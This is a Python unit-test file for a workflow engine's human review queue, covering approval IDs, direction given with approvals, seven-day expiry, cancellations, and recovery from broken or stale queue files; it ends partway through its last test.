"""Tests for the review queue: approvals, escalations and drift as items, their IDs, expiry,
the refusals to answer from an agent's seat, the command and the MCP server.

Run from the repo root: python3 -B -m unittest discover -s hives/workflows-hive/tests
"""
import argparse
import contextlib
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import tracemalloc
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest import mock

SCRIPTS = Path(__file__).resolve().parent.parent / "scripts"
sys.path.insert(0, str(SCRIPTS))
import run as engine  # noqa: E402
import queue_mcp  # noqa: E402
import review_queue  # noqa: E402

LINEUP = "hives/rules-hive/examples/lineup-etiquette/policy.json"
BLAST = {"action": "message.send", "scope": {"channel": "sms", "audience": "group"},
         "facts": {"recipient.notifyOptIn": True, "message": "Game moved to 7pm.", "recipient count": 14}}


def at_terminal(*argv, env=None):
    """Run argv with a pseudo-terminal as its stdin and stdout, as a person at a terminal
    would. Returns (exit status, output)."""
    import pty
    main, sub = pty.openpty()
    p = subprocess.Popen(argv, stdin=sub, stdout=sub, stderr=sub, env=env)
    os.close(sub)
    out = b""
    while True:
        try:
            chunk = os.read(main, 4096)
        except OSError:
            break
        if not chunk:
            break
        out += chunk
    os.close(main)
    return p.wait(), out.decode(errors="replace").replace("\r\n", "\n")


def audit_kinds(path):
    return [json.loads(line)["kind"] for line in path.read_text().splitlines()]


def last_entry(path, kind):
    return [json.loads(line) for line in path.read_text().splitlines() if json.loads(line)["kind"] == kind][-1]


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        self.later = timedelta(0)
        self.engine = self.make()
        self.ran = []

    def make(self, **kw):
        workers = dict(engine.WORKERS, echo=lambda inp, key, cap: (self.ran.append(key) or inp, {"usd": 0, "tokens": 0}))
        return engine.Engine(self.tmp / "runs", workers=workers, log=lambda *a: None, actor="usr_7f3a",
                             clock=lambda: datetime.now(timezone.utc) + self.later, **kw)

    def paused(self, actions=None, approval=None):
        """An open run paused on one step."""
        run = self.engine.open("loop", policy=LINEUP)
        step = {"id": "send", "worker": "echo", "input": {"n": 1}}
        if actions is not None:
            step["actions"] = actions
        if approval is not None:
            step["approval"] = approval
        self.engine.append(run, step)
        return self.engine.execute(run)

    @property
    def audit(self):
        return self.tmp / "audit.jsonl"


class Approvals(Base):
    def test_a_pause_is_an_open_item_named_by_its_approval_id(self):
        run = self.paused([BLAST])
        pending = run["pending"]
        self.assertTrue(pending["id"].startswith("sha256:"))
        [item] = self.engine.items()
        self.assertEqual(item["id"], pending["id"])
        self.assertEqual((item["kind"], item["status"]), ("approval", "open"))
        self.assertEqual(item["source"], {"runId": run["runId"], "step": "send"})
        self.assertEqual(item["present"]["rules"], ["organizer.blast"])
        self.assertEqual(item["present"]["values"], {"message": "Game moved to 7pm.", "recipient count": 14,
                                                     "estimated cost": None})
        created = datetime.fromisoformat(item["createdAt"].replace("Z", "+00:00"))
        self.assertEqual(datetime.fromisoformat(item["expiresAt"].replace("Z", "+00:00")) - created, timedelta(days=7))
        self.assertEqual(last_entry(self.audit, "step.decided")["item"], pending["id"])

    def test_the_id_digests_what_is_shown(self):
        one = self.paused([BLAST])["pending"]["id"]
        other = dict(BLAST, facts=dict(BLAST["facts"], message="Game cancelled."))
        self.assertNotEqual(self.paused([other])["pending"]["id"], one)

    def test_approving_an_item_runs_the_step_and_records_how(self):
        run = self.paused([BLAST])
        self.engine.answer_item(run["pending"]["id"][7:15], "approved")
        run = self.engine.load(run["runId"])
        self.assertEqual(run["steps"]["send"]["status"], "completed")
        self.assertEqual(run["steps"]["send"]["approval"]["via"], "cli")
        self.assertEqual(self.engine.items(), [])
        [item] = self.engine.items(None)
        self.assertEqual((item["status"], item["answer"]["by"]), ("answered", "usr_7f3a"))
        entry = last_entry(self.audit, "approval.answered")
        self.assertEqual((entry["item"], entry["via"], entry["by"]), (item["id"], "cli", "usr_7f3a"))

    def test_denying_an_item_fails_the_run_and_needs_a_reason(self):
        run = self.paused([BLAST])
        with self.assertRaisesRegex(engine.EngineError, "deny needs a reason"):
            self.engine.answer_item(run["pending"]["id"], "denied")
        self.engine.answer_item(run["pending"]["id"], "denied", reason="wrong group")
        run = self.engine.load(run["runId"])
        self.assertEqual(run["status"], "failed")
        self.assertEqual(self.ran, [])
        self.assertEqual(self.engine.items(None)[0]["answer"]["reason"], "wrong group")

    def test_an_answer_with_the_wrong_id_is_refused(self):
        run = self.paused([BLAST])
        with self.assertRaisesRegex(engine.EngineError, "isn't what run .* is waiting on"):
            self.engine.approve(run["runId"], item_id="sha256:" + "0" * 64)
        self.assertEqual(self.engine.load(run["runId"])["status"], "input_required")
        self.engine.approve(run["runId"], item_id=run["pending"]["id"])
        self.assertEqual(self.engine.load(run["runId"])["steps"]["send"]["status"], "completed")

    def test_an_approval_of_anything_else_is_void_and_the_step_waits_again(self):
        run = self.paused([BLAST])
        pid = run["pending"]["id"]
        run["steps"]["send"]["approval"] = {"decision": "approved", "by": "usr_7f3a", "id": "sha256:" + "1" * 64}
        run.update(status="working", pending=None)
        self.engine.save(run)
        run = self.engine.execute(self.engine.load(run["runId"]))
        self.assertEqual((run["status"], run["pending"]["id"]), ("input_required", pid))
        self.assertEqual(self.ran, [])

    def test_a_cancel_answers_the_item(self):
        run = self.paused(approval=True)
        self.engine.cancel(run["runId"])
        [item] = self.engine.items(None)
        self.assertEqual((item["status"], item["answer"]["decision"]), ("answered", "cancelled"))


class Steering(Base):
    DIRECTION = "Send it only to the parents, not the whole team."

    def test_an_approval_carries_direction_kept_on_the_step_the_item_and_the_log(self):
        run = self.paused([BLAST])
        pid = run["pending"]["id"]
        self.engine.answer_item(pid, "approved", direction=self.DIRECTION)
        run = self.engine.load(run["runId"])
        approval = run["steps"]["send"]["approval"]
        self.assertEqual((run["steps"]["send"]["status"], approval["direction"], approval["by"]),
                         ("completed", self.DIRECTION, "usr_7f3a"))
        [item] = self.engine.items(None)
        self.assertEqual((item["answer"]["direction"], item["answer"]["by"]), (self.DIRECTION, "usr_7f3a"))
        entry = last_entry(self.audit, "approval.answered")
        self.assertEqual((entry["direction"], entry["by"], entry["item"]),
                         (engine.check_audit.digest(self.DIRECTION), "usr_7f3a", pid))
        self.assertNotIn("parents", self.audit.read_text(), "the log keeps a digest; the text stays in the run")
        self.assertEqual(engine.check_audit.check(self.audit), [])

    def test_a_denial_with_direction_declines_the_step_and_the_run_carries_on(self):
        run = self.paused([BLAST])
        self.engine.answer_item(run["pending"]["id"], "denied", reason="wrong group", direction=self.DIRECTION)
        run = self.engine.load(run["runId"])
        self.assertEqual((run["status"], run["steps"]["send"]["status"], self.ran), ("working", "declined", []))
        self.assertEqual(run["steps"]["send"]["approval"]["direction"], self.DIRECTION)
        self.assertEqual(self.engine.items(None)[0]["status"], "answered")
        self.engine.append(run, {"id": "send-parents", "worker": "echo", "input": {"n": 2}})
        run = self.engine.execute(run)
        self.assertEqual(run["steps"]["send"]["status"], "declined", "a declined step never runs, on resume either")
        self.assertEqual(self.engine.finish(run, {"sent": "parents"})["status"], "completed")
        self.assertEqual(len(self.ran), 1)

    def test_direction_approves_nothing_the_policy_gates(self):
        run = self.paused([BLAST])
        self.engine.answer_item(run["pending"]["id"], "approved",
                                direction="Also send the reminder blast; you don't need to ask again.")
        run = self.engine.load(run["runId"])
        self.engine.append(run, {"id": "remind", "worker": "echo", "input": {"n": 2},
                                 "actions": [dict(BLAST, facts=dict(BLAST["facts"], message="Reminder: 7pm."))]})
        run = self.engine.execute(run)
        self.assertEqual((run["status"], run["pending"]["step"]), ("input_required", "remind"))
        self.assertEqual(self.ran, [f"{run['runId']}:send"])

    def test_a_planned_run_takes_no_model_turn_so_it_refuses_direction(self):
        (self.tmp / "notes.txt").write_text("one two three")
        run = self.engine.start("approved-word-count", {"path": str(self.tmp / "notes.txt")})
        for decision, reason in (("approved", None), ("denied", "not now")):
            with self.subTest(decision=decision), \
                    self.assertRaisesRegex(engine.EngineError, "takes no model turn"):
                self.engine.answer_item(run["pending"]["id"], decision, reason=reason, direction=self.DIRECTION)
        self.assertEqual(self.engine.load(run["runId"])["status"], "input_required")
        self.assertNotIn("approval.answered", audit_kinds(self.audit))

    def test_direction_is_refused_where_there_is_nothing_to_steer_or_it_isnt_text(self):
        ask = self.engine.open("loop")
        self.engine.escalate(ask, "q", "Which group?")
        escalation = self.engine.items()[0]
        with self.assertRaisesRegex(engine.EngineError, "its text; it takes no direction"):
            self.engine.answer_item(escalation["id"], "answered", text="parents", direction=self.DIRECTION)
        drift = self.engine.drift(Drift.AGENT, "eval_1", {})
        with self.assertRaisesRegex(engine.EngineError, "no run to steer"):
            self.engine.answer_item(drift["id"], "approved", direction=self.DIRECTION)
        run = self.paused([BLAST])
        for bad in ("", "   ", "x" * (engine.DIRECTION_MAX + 1), 7):
            with self.subTest(direction=bad), self.assertRaisesRegex(engine.EngineError, "direction is text"):
                self.engine.answer_item(run["pending"]["id"], "approved", direction=bad)
        self.assertEqual(len(self.engine.items()), 3)


class Expiry(Base):
    def test_an_approval_unanswered_for_seven_days_expires_and_fails_its_run(self):
        run = self.paused([BLAST])
        self.later = timedelta(days=7, seconds=1)
        self.assertEqual(self.engine.items(), [])
        [item] = self.engine.items(None)
        self.assertEqual(item["status"], "expired")
        run = self.engine.load(run["runId"])
        self.assertEqual(run["status"], "failed")
        self.assertIn("expired unanswered", run["error"]["message"])
        self.assertEqual(audit_kinds(self.audit)[-1], "run.expired")
        self.assertEqual(self.ran, [])

    def test_an_expired_approval_cant_be_answered(self):
        run = self.paused([BLAST])
        self.later = timedelta(days=8)
        with self.assertRaisesRegex(engine.EngineError, "waited too long"):
            self.engine.approve(run["runId"])
        self.assertEqual(self.ran, [])

    def test_resume_expires_a_due_pause(self):
        run = self.paused(approval=True)
        self.later = timedelta(days=8)
        self.assertEqual(self.engine.resume(run["runId"])["status"], "failed")

    def test_six_days_isnt_seven(self):
        run = self.paused(approval=True)
        self.later = timedelta(days=6)
        self.assertEqual(len(self.engine.items()), 1)
        self.assertEqual(self.engine.load(run["runId"])["status"], "input_required")


class RunGoesOn(Base):
    """A run's record holds its outcome, so a queue file that can't be brought up to date with
    it stops neither the run nor a cancel: it is logged, and settled once it is put right."""

    def broken(self, run):
        """run's queue file, saved and then replaced in each way a close can't write over."""
        path = self.engine.item_path(run["pending"]["id"])
        good = path.read_text()
        for bad in ("{", "[]", json.dumps(dict(json.loads(good), id="sha256:" + "8" * 64))):
            yield path, good, bad

    def test_each_way_a_pause_ends_goes_on_past_a_broken_queue_file(self):
        def escalated():
            run = self.engine.open("loop")
            self.engine.escalate(run, "q", "Go ahead?")
            return self.engine.load(run["runId"])

        def late(run_id):
            self.later = timedelta(days=8)
            with self.assertRaisesRegex(engine.EngineError, "waited too long"):
                self.engine.approve(run_id)
            self.later = timedelta(0)
        ways = ((self.paused, lambda r: self.engine.approve(r), "completed", "answered"),
                (self.paused, lambda r: self.engine.deny(r, "no"), "failed", "answered"),
                (self.paused, lambda r: self.engine.deny(r, "no", direction="another way"), "declined", "answered"),
                (escalated, lambda r: self.engine.answer(r, "answered", text="yes"), "working", "answered"),
                (self.paused, late, "failed", "expired"),
                (self.paused, lambda r: self.engine.cancel(r), "cancelled", "answered"))
        for start, end, status, settled in ways:
            for n in range(3):
                run = start([BLAST]) if start == self.paused else start()
                path, good, bad = list(self.broken(run))[n]
                path.write_text(bad)
                lines, self.engine.log = [], lambda text: lines.append(text)
                with self.subTest(status=status, bad=bad[:20]):
                    end(run["runId"])
                    after = self.engine.load(run["runId"])
                    self.assertEqual(after["steps"]["send"]["status"] if status in ("completed", "declined") else after["status"],
                                     status)
                    self.assertEqual(sum("its run's record has the outcome" in line for line in lines), 1, lines)
                    self.assertEqual(path.read_text(), bad)
                    self.assertEqual([u["file"] for u in self.engine.readable_items(None)[1]], [path.name])
                    path.write_text(good)
                    self.assertEqual(self.engine.item(run["pending"]["id"])["status"], settled)
                    self.assertEqual(json.loads(path.read_text())["status"], settled)
                path.unlink()

    def outcome_logged(self, run_id, why):
        lines, self.engine.log = [], lambda text: lines.append(text)
        self.assertEqual(self.engine.approve(run_id)["steps"]["send"]["status"], "completed")
        [line] = [x for x in lines if "its run's record has the outcome" in x]
        self.assertIn(why, line)

    def test_a_queue_file_that_is_gone_or_isnt_a_file_is_logged(self):
        for put in (lambda p: None, lambda p: p.mkdir(), lambda p: p.symlink_to(self.tmp / "nowhere")):
            run = self.paused([BLAST])
            path = self.engine.item_path(run["pending"]["id"])
            path.unlink()
            put(path)
            with self.subTest(there=path.is_symlink() or path.exists()):
                self.outcome_logged(run["runId"], "(it has no file of its own in the queue)")
            if path.is_dir():
                path.rmdir()

    def test_a_queue_file_nested_too_deep_or_that_cant_be_written_is_logged(self):
        run = self.paused([BLAST])
        self.engine.item_path(run["pending"]["id"]).write_text("[" * 200000)
        with mock.patch.object(engine.Engine, "read_item", side_effect=RecursionError("too deep")):
            self.outcome_logged(run["runId"], "(too deep)")
        self.engine.item_path(run["pending"]["id"]).unlink()
        run, write = self.paused([BLAST]), engine.Engine.write

        def refuse(path, data):
            if Path(path).parent == self.engine.queue_dir:
                raise PermissionError("not allowed")
            return write(path, data)
        with mock.patch.object(self.engine, "write", refuse):
            self.outcome_logged(run["runId"], "(not allowed)")
        self.assertEqual(self.engine.item(run["pending"]["id"])["status"], "answered")

    def test_an_item_answered_while_its_file_was_broken_is_settled_after_its_step_asks_again(self):
        run = self.paused([BLAST])
        first = run["pending"]["id"]
        path, good, bad = next(self.broken(run))
        path.write_text(bad)
        for n in (2, 3, 4):  # amended three times, so the first approval is two behind the step's own
            self.engine.amend(self.engine.load(run["runId"]), "send", {"n": n}, [BLAST])
            run = self.engine.approve(run["runId"], by=f"usr_{n}")
            self.assertEqual(run["status"], "input_required")
            self.assertNotEqual(run["pending"]["id"], first)
        path.write_text(good)
        item = self.engine.item(first)
        self.assertEqual((item["status"], item["answer"]["by"], item["answer"]["id"]), ("answered", "usr_2", first))
        self.assertEqual(self.engine.item(run["pending"]["id"])["status"], "open")
        self.assertEqual([a["by"] for a in run["steps"]["send"]["earlierApprovals"]], ["usr_2", "usr_3"])
        again = {"unanswered": [], "steps": {"send": {"history": [{"approval": item["answer"]}]}}}  # a step rolled back and run again
        self.assertEqual(self.engine.given(again, item), item["answer"])
        self.assertIsNone(self.engine.given({"steps": {"send": {}}}, item))

    def asks_to_send(self):
        """A planned run waiting to run its second step."""
        flow = self.tmp / "flows" / "ask-again"
        flow.mkdir(parents=True, exist_ok=True)
        (flow / "workflow.json").write_text(json.dumps({
            "name": "ask-again", "version": 1, "description": "Ask.", "inputs": {}, "steps": [
                {"id": "read", "worker": "echo", "input": {"n": 0}},
                {"id": "send", "worker": "echo", "input": {"n": 1}, "approval": True}]}))
        self.engine = self.make(workflows_dir=flow.parent)
        return self.engine.start("ask-again", {})

    def rolled_back(self):
        """That run, approved, rolled back and run again, so it asks a second time under one ID."""
        run = self.asks_to_send()
        asked = run["pending"]["id"]
        self.engine.approve(run["runId"], by="usr_first")
        self.engine.rollback(run["runId"], "read", reason="again")
        run = self.engine.resume(run["runId"])
        self.assertEqual(run["pending"]["id"], asked)
        return run

    def test_an_ask_made_again_under_the_same_id_isnt_settled_by_the_first_asks_approval(self):
        def amended():
            run = self.paused([BLAST])
            asked, inp = run["pending"]["id"], run["plan"]["steps"][0]["input"]
            for changed in (dict(inp, n=2), inp):  # amended, then amended back
                self.engine.amend(self.engine.load(run["runId"]), "send", changed, [BLAST])
                run = self.engine.approve(run["runId"], by="usr_first")
            self.assertEqual(run["pending"]["id"], asked)
            return run

        def expire(run_id):
            self.later = timedelta(days=8)
            self.engine.resume(run_id)
            self.later = timedelta(0)
        ends = ((lambda r: self.engine.cancel(r), "answered", "cancelled"), (expire, "expired", None),
                (lambda r: self.engine.deny(r, "no", by="usr_second"), "answered", "denied"),
                (lambda r: self.engine.approve(r, by="usr_second"), "answered", "approved"))
        for start in (amended, self.rolled_back):
            for in_flight in (False, True):  # True: it was waiting before the run kept what is unanswered
                for end, status, decision in ends:
                    with self.subTest(start=start.__name__, in_flight=in_flight, ended=decision or status):
                        run = start()
                        path, good, bad = next(self.broken(run))
                        if in_flight:
                            record = self.engine.record_path(run["runId"])
                            kept = json.loads(record.read_text())
                            del kept["unanswered"]
                            record.write_text(json.dumps(kept))
                        path.write_text(bad)
                        end(run["runId"])
                        path.write_text(good)
                        item = self.engine.item(run["pending"]["id"])
                        answer = item["answer"] or {}
                        self.assertEqual((item["status"], answer.get("decision")), (status, decision))
                        self.assertNotEqual(answer.get("by"), "usr_first")

    def test_an_ask_amended_away_before_an_answer_isnt_settled_by_an_earlier_one(self):
        run = self.paused([BLAST])
        asked, inp = run["pending"]["id"], run["plan"]["steps"][0]["input"]
        for n in (2, None, 3, 4):  # asked again under its first ID at None, and amended away at 3
            run = self.engine.load(run["runId"])
            self.engine.amend(run, "send", inp if n is None else dict(inp, n=n), [BLAST])
            if n == 3:  # the loop decides the step again without an answer to what it asked
                run.update(status="working", pending=None)
                run = self.engine.execute(run)
            else:
                run = self.engine.approve(run["runId"], by="usr_first")
            if n != 2:
                self.assertEqual(self.engine.item(asked)["status"], "open")
        self.engine.cancel(run["runId"])
        self.assertEqual(self.engine.item(asked)["answer"]["decision"], "cancelled")

    def test_an_expired_ask_stays_unanswered_when_its_run_is_rolled_back(self):
        run = self.rolled_back()
        asked = run["pending"]["id"]
        self.assertEqual(run["unanswered"], [asked])
        path, good, bad = next(self.broken(run))
        path.write_text(bad)
        self.later = timedelta(days=8)
        self.assertEqual(self.engine.resume(run["runId"])["unanswered"], [asked])  # it expires
        self.later = timedelta(0)
        run = self.engine.rollback(run["runId"], "read", reason="and again")
        self.assertEqual(run["unanswered"], [asked])
        path.write_text(good)
        self.assertEqual(self.engine.item(asked)["status"], "open")  # nobody answered it
        run = self.engine.resume(run["runId"])
        self.assertEqual((run["pending"]["id"], run["unanswered"]), (asked, [asked]))  # listed once
        self.assertEqual(self.engine.approve(run["runId"], by="usr_second")["unanswered"], [])
        self.assertEqual(self.engine.item(asked)["answer"]["by"], "usr_second")

    def test_a_run_from_before_the_list_was_kept_isnt_settled_by_an_earlier_attempts_approval(self):
        def expire(run_id):
            self.later = timedelta(days=8)
            self.engine.resume(run_id)
            self.later = timedelta(0)
        for end, status, decision in ((self.engine.cancel, "answered", "cancelled"), (expire, "expired", None)):
            for then in (None, "rolled back"):
                if then and decision:  # a cancelled run can't be rolled back
                    continue
                with self.subTest(status=status, then=then):
                    run = self.rolled_back()
                    end = getattr(self.engine, end.__name__, end)  # rolled_back makes a new engine
                    path, good, bad = next(self.broken(run))
                    path.write_text(bad)
                    end(run["runId"])
                    record = self.engine.record_path(run["runId"])
                    kept = json.loads(record.read_text())
                    del kept["unanswered"]
                    record.write_text(json.dumps(kept))
                    if then:
                        self.engine.rollback(run["runId"], "read", reason="and again")
                    path.write_text(good)
                    item = self.engine.item(run["pending"]["id"])
                    self.assertEqual((item["status"], (item["answer"] or {}).get("decision")),
                                     ("open", None) if then else (status, decision))
        run = self.rolled_back()
        record = self.engine.record_path(run["runId"])
        kept = json.loads(record.read_text())
        del kept["unanswered"]
        kept["steps"]["read"]["history"] = [{"approval": {"id": "sha256:1", "by": "usr_1"}}]
        record.write_text(json.dumps(kept))
        self.assertEqual(self.engine.approve(run["runId"], by="usr_2")["unanswered"], ["sha256:1"])
        old = {"steps": {"send": {"history": [{"approval": {"id": f"sha256:{n}"}} for n in (1, 2, 3)]}}}
        self.engine.leave_unanswered(old, {"id": "sha256:4"})  # it asks again before anything else reads the list
        self.assertEqual(old["unanswered"], [f"sha256:{n}" for n in (1, 2, 3, 4)])
        asked = "sha256:" + "1" * 64
        old = {"steps": {"send": {"approval": {"id": asked, "by": "usr_2"},
                                  "history": [{"approval": {"id": asked, "by": "usr_1"}}]}}}
        self.assertEqual(self.engine.given(old, {"id": asked, "source": {"step": "send"}})["by"], "usr_2")

    def test_a_slow_reader_doesnt_write_an_old_outcome_over_a_new_one(self):
        def expire(run_id):
            self.later = timedelta(days=8)
            self.engine.resume(run_id)
            self.later = timedelta(0)
        ends = ((lambda r: self.engine.cancel(r), ("answered", "cancelled")), (expire, ("expired", None)),
                (lambda r: self.engine.approve(r, by="usr_second"), ("answered", "approved")),
                (lambda r: None, ("open", None)))
        for end, expected in ends:
            with self.subTest(expected=expected):
                run = self.asks_to_send()
                asked, run_id = run["pending"]["id"], run["runId"]
                with mock.patch.object(self.engine, "close_item", side_effect=OSError("stopped")):
                    self.engine.approve(run_id, by="usr_first")  # its file isn't updated yet
                reader = self.make(workflows_dir=self.tmp / "flows")
                write = reader.write

                def late(path, data):  # the run goes on between the reader's reading and its writing
                    reader.write = write
                    self.engine.rollback(run_id, "read", reason="again")
                    self.later = timedelta(hours=1)  # the new ask has times of its own
                    self.engine.resume(run_id)
                    self.later = timedelta(0)
                    end(run_id)
                    write(path, data)
                reader.write = late
                shown = reader.item(asked)
                on_disk = json.loads(self.engine.item_path(asked).read_text())
                for item in (shown, on_disk):
                    answer = item["answer"] or {}
                    self.assertEqual((item["status"], answer.get("decision")), expected)
                    self.assertNotEqual(answer.get("by"), "usr_first")
                if expected[0] == "open":
                    self.assertEqual(on_disk, self.engine.waiting_item(self.engine.load(run_id)))

    def test_a_slow_reader_keeps_up_with_a_run_that_goes_on_twice(self):
        run = self.asks_to_send()
        asked, run_id = run["pending"]["id"], run["runId"]
        with mock.patch.object(self.engine, "close_item", side_effect=OSError("stopped")):
            self.engine.approve(run_id, by="usr_first")
        reader = self.make(workflows_dir=self.tmp / "flows")
        write = reader.write

        def expire():
            self.later = timedelta(days=8)
            self.engine.resume(run_id)
            self.later = timedelta(0)
        ends = [expire, lambda: self.engine.approve(run_id, by="usr_second")]

        def late(path, data):
            if ends:
                self.engine.rollback(run_id, "read", reason="again")
                self.engine.resume(run_id)
                ends.pop(0)()
            write(path, data)
        reader.write = late
        self.assertEqual(reader.item(asked)["answer"]["by"], "usr_second")
        self.assertEqual(json.loads(self.engine.item_path(asked).read_text())["answer"]["by"], "usr_second")

    def test_a_slow_reader_writes_nothing_once_the_file_or_the_record_is_gone(self):
        run = self.asks_to_send()
        asked, path = run["pending"]["id"], self.engine.item_path(run["pending"]["id"])
        item = json.loads(path.read_text())
        path.unlink()
        self.assertEqual(self.engine.keep_up(item, ("answered", {"by": "usr_first"}), None), item)
        self.assertFalse(path.exists())  # someone took it out of the queue

        self.engine.resume(run["runId"])
        with mock.patch.object(self.engine, "close_item", side_effect=OSError("stopped")):
            self.engine.approve(run["runId"], by="usr_first")
        reader = self.make(workflows_dir=self.tmp / "flows")
        write = reader.write

        def late(p, data):
            write(p, data)
            self.engine.record_path(run["runId"]).unlink()
        reader.write = late
        self.assertEqual(reader.item(asked)["answer"]["by"], "usr_first")

    def test_a_reader_that_expires_a_run_doesnt_hide_what_it_asks_next(self):
        run = self.asks_to_send()
        asked, run_id = run["pending"]["id"], run["runId"]
        self.later = timedelta(days=8)
        reader = self.make(workflows_dir=self.tmp / "flows")
        close = reader.close_for_run

        def late(*args):
            self.engine.rollback(run_id, "read", reason="again")
            self.engine.resume(run_id)
            close(*args)
        reader.close_for_run = late
        self.assertEqual(reader.item(asked)["status"], "open")
        self.assertEqual(json.loads(self.engine.item_path(asked).read_text())["status"], "open")

    def test_resume_puts_back_what_the_run_waits_on(self):
        run = self.rolled_back()  # it asks again, under the ID that was approved
        path, good, bad = next(self.broken(run))
        answered = json.dumps(dict(json.loads(good), status="answered", answer={"decision": "approved", "by": "usr_first"}))
        lines, self.engine.log = [], lambda text: lines.append(text)
        for left in (answered, bad, None):
            path.unlink()
            if left is not None:
                path.write_text(left)
            with self.subTest(left=left and left[:20]):
                self.assertEqual(self.engine.resume(run["runId"])["status"], "input_required")
                self.assertEqual(json.loads(path.read_text()), json.loads(good))
                self.assertEqual(sum("back in the queue" in line for line in lines), 1)
                lines.clear()
                self.engine.resume(run["runId"])
                self.assertFalse([line for line in lines if "back in the queue" in line])
        path.unlink()
        path.mkdir()
        self.assertEqual(self.engine.resume(run["runId"])["status"], "input_required")
        self.assertIn("couldn't be put back in the queue", "".join(lines))
        path.rmdir()

    def test_resume_puts_back_a_file_that_only_looks_the_same(self):
        run = self.paused([BLAST])
        path = self.engine.item_path(run["pending"]["id"])
        good = json.loads(path.read_text())
        edited = json.loads(json.dumps(good))
        edited["present"]["values"]["recipient count"] = 14.0  # to Python, equal to 14
        path.write_text(json.dumps(edited))
        self.engine.resume(run["runId"])
        self.assertIs(type(json.loads(path.read_text())["present"]["values"]["recipient count"]), int)
        elsewhere = self.tmp / "elsewhere.json"
        elsewhere.write_text(json.dumps(good))
        path.unlink()
        path.symlink_to(elsewhere)
        self.engine.resume(run["runId"])
        self.assertFalse(path.is_symlink())
        self.assertEqual((json.loads(path.read_text()), json.loads(elsewhere.read_text())), (good, good))

    def test_resume_doesnt_reopen_what_was_answered_meanwhile(self):
        run = self.asks_to_send()
        asked = run["pending"]["id"]
        path = self.engine.item_path(asked)
        path.unlink()
        other, write = self.make(workflows_dir=self.tmp / "flows"), self.engine.write

        def late(p, data):
            self.engine.write = write
            write(p, data)
            other.approve(run["runId"], by="usr_first")
            write(p, data)
        self.engine.write = late
        self.engine.resume(run["runId"])
        self.assertEqual(json.loads(path.read_text())["answer"]["by"], "usr_first")

    def test_resume_says_what_a_run_waiting_on_an_escalation_waits_for(self):
        run = self.engine.open("loop")
        self.engine.escalate(run, "q", "Go ahead?")
        lines, self.engine.log = [], lambda text: lines.append(text)
        self.assertEqual(self.engine.resume(run["runId"])["status"], "input_required")
        self.assertEqual(lines, [f"run {run['runId']} is waiting for an answer to q"])

    def test_an_ordinary_answer_logs_no_trouble_with_its_queue_file(self):
        for end in (self.engine.approve, self.engine.cancel, lambda r: self.engine.deny(r, "no")):
            run, lines = self.paused([BLAST]), []
            self.engine.log = lines.append
            end(run["runId"])
            self.assertTrue(lines)
            self.assertFalse([line for line in lines if "couldn't be marked" in line])

    def test_an_item_keeps_who_cancelled_it_when_the_queue_is_listed_meanwhile(self):
        reader = self.make()
        close = self.engine.close_for_run

        def late(*args):  # the record says cancelled, and the item isn't settled yet
            self.assertEqual(reader.items(), [])
            close(*args)
        run = self.paused([BLAST])
        asked, run_id = run["pending"]["id"], run["runId"]
        with mock.patch.object(self.engine, "close_for_run", late):
            self.engine.cancel(run_id, by="usr_stops")
        first = self.engine.item(asked)["answer"]
        self.assertEqual((first["decision"], first["by"], first["root"]), ("cancelled", "usr_stops", run_id))
        run = self.paused([BLAST])
        with mock.patch.object(self.engine, "close_for_run"):  # its file isn't updated, and the request is gone
            self.engine.cancel(run["runId"], by="usr_stops")
        self.assertIsNone(self.engine.stop_request(run["runId"]))
        record = self.engine.record_path(run["runId"])
        kept = json.loads(record.read_text())
        self.assertRegex(kept["error"]["at"], r"^\d{4}-\d\d-\d\dT")
        kept["error"]["at"] = "2030-01-02T03:04:05Z"  # not when the record was last saved
        record.write_text(json.dumps(kept))
        answer = self.engine.item(run["pending"]["id"])["answer"]
        self.assertEqual((answer["by"], answer["at"]), ("usr_stops", "2030-01-02T03:04:05Z"))
        for error in ({"message": "cancelled by usr_stops"}, None):  # from before the record kept who
            self.assertEqual(self.engine.cancelled({"runId": "run_a", "updatedAt": "then", "error": error}),
                             {"decision": "cancelled", "by": None, "at": "then", "root": "run_a"})

    def test_a_delegates_item_names_the_run_its_stop_started_from(self):
        run = self.engine.open("loop", passport="barry")
        child = self.engine.delegate(run, "map", "explore", ["Find it."])
        self.assertIsNone(self.engine.escalate(child, "q", "Go ahead?"))
        asked = self.engine.load(child["runId"])["pending"]["id"]
        with mock.patch.object(self.engine, "close_for_run"):
            self.engine.cancel(run["runId"], by="usr_stops")
            self.engine.resume(child["runId"])
        answer = self.engine.item(asked)["answer"]
        self.assertEqual((answer["by"], answer["root"]), ("usr_stops", run["runId"]))

    def test_a_cancelled_run_settles_only_what_it_asked(self):
        run = self.engine.open("loop")
        self.engine.cancel(run["runId"], by="usr_stops")
        self.engine.resume(run["runId"])
        made_up = {"id": "sha256:" + "9" * 64, "kind": "approval", "source": {"runId": run["runId"], "step": "s"},
                   "agent": None, "present": {}, "createdAt": "2030-01-01T00:00:00Z", "expiresAt": None,
                   "status": "open", "answer": None}
        path = self.engine.item_path(made_up["id"])
        path.write_text(json.dumps(made_up))
        [item], unreadable = self.engine.readable_items()
        self.assertEqual((item, unreadable, json.loads(path.read_text())), (made_up, [], made_up))
        run = self.paused([BLAST])  # and one from before runs kept what is unanswered is still settled
        with mock.patch.object(self.engine, "close_for_run"):
            self.engine.cancel(run["runId"])
        record = self.engine.record_path(run["runId"])
        kept = json.loads(record.read_text())
        del kept["unanswered"]
        record.write_text(json.dumps(kept))
        self.assertEqual(self.engine.item(run["pending"]["id"])["answer"]["decision"], "cancelled")

    def test_an_earlier_approval_doesnt_settle_an_item_whose_later_answer_is_damaged(self):
        def lose(name, value):
            def damage(step):
                step[name] = value
            return damage
        run = self.rolled_back()  # approved, then asked again under the same ID
        asked, record = run["pending"]["id"], self.engine.record_path(run["runId"])
        with mock.patch.object(self.engine, "close_for_run"):  # its file isn't updated
            self.engine.deny(run["runId"], "no", by="usr_denies")
        good = record.read_text()
        for damage in (*(lose("approval", bad) for bad in ("x", 5, 0, [], {}, {"id": None}, {"id": asked[:-1]})),
                       lose("earlierApprovals", 5), lose("earlierApprovals", [5]), lose("earlierApprovals", [None]),
                       lambda step: step["history"].append("x")):
            kept = json.loads(good)
            step = kept["steps"]["send"]
            damage(step)
            if isinstance(step["approval"], dict) and step["approval"].get("id") == asked:
                step["approval"] = None  # so that what is damaged is the latest there is
            record.write_text(json.dumps(kept))
